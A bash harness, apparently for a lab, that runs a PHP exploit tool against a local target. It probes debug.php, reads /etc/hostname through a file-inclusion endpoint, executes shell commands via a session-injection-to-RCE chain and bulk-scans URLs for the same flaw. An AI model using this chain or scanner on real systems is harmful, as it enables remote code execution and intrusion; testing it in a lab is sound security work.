#!/usr/bin/env bash
# Uji php2shell: cve109619, exploit session-injection + LFI, bulk scan.
# TIDAK ada upload.php / form upload di lab. Endpoint multipart = view.php.
# Usage: ./test-php2shell.sh [base_url] [output_file]
set -uo pipefail
BASE="${1:-http://127.0.0.1:8090}"
OUT="${2:-evidence/php2shell-hasil-uji.txt}"
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
mkdir -p "$(dirname "$OUT")"
cd "$ROOT"

for i in $(seq 1 90); do
  code=$(curl -s -o /dev/null -w '%{http_code}' "$BASE/" 2>/dev/null || echo 000)
  if [ "$code" = "200" ]; then
    echo "[*] Target siap setelah ${i}s" >&2
    break
  fi
  [ "$i" -eq 90 ] && { echo "[!] Target tidak siap setelah 90 detik" >&2; exit 1; }
  sleep 1
done

PY="${PYTHON:-python3}"
TOOL="tools/php2shell.py"

{
  echo "==================================================================="
  echo " HASHIL UJI php2shell (CVE-2026-109619) - $(date -u +%Y-%m-%dT%H:%M:%SZ)"
  echo " Target: $BASE"
  echo " Chain : session injection -> LFI (view.php) -> RCE -> shell"
  echo " Upload form / upload.php: TIDAK ADA"
  echo "==================================================================="
  echo
  echo "[0] Recon debug.php:"
  curl -s "$BASE/debug.php" | sed 's/^/    /'
  echo
  echo "[1] HTTP status endpoint:"
  echo "    /          -> $(curl -s -o /dev/null -w '%{http_code}' "$BASE/")"
  echo "    /view.php  -> $(curl -s -o /dev/null -w '%{http_code}' "$BASE/view.php?file=/etc/hostname")"
  echo "    /debug.php -> $(curl -s -o /dev/null -w '%{http_code}' "$BASE/debug.php")"
  echo
  echo "[2] CVE-2026-109619 probe (session_inject -> RFC1867 -> sentinel):"
  "$PY" "$TOOL" cve109619 -t "$BASE" -c 'id' 2>&1 | sed 's/^/    /'
  echo
  echo "[3] EXPLOIT (session injection + LFI) -c 'id':"
  "$PY" "$TOOL" exploit -t "$BASE" -c 'id' 2>&1 | sed 's/^/    /'
  echo
  echo "[4] EXPLOIT -c 'whoami && pwd && uname -a':"
  "$PY" "$TOOL" exploit -t "$BASE" -c 'whoami && pwd && uname -a' 2>&1 | sed 's/^/    /'
  echo
  echo "[5] BULK SCAN (non-interactive - jawab n saat prompt shell):"
  printf 'n\n' | "$PY" "$TOOL" scan --urls "$BASE" --workers 2 2>&1 | sed 's/^/    /'
  echo
  echo "==================================================================="
  echo " SELESAI. Target vulnerable bila exploit mencetak RCE CONFIRMED"
  echo " dan scan menandai VULNERABLE (bukan PATCHED)."
  echo "==================================================================="
} 2>&1 | tee "$OUT"

grep -q 'RCE CONFIRMED' "$OUT" && exit 0 || exit 1
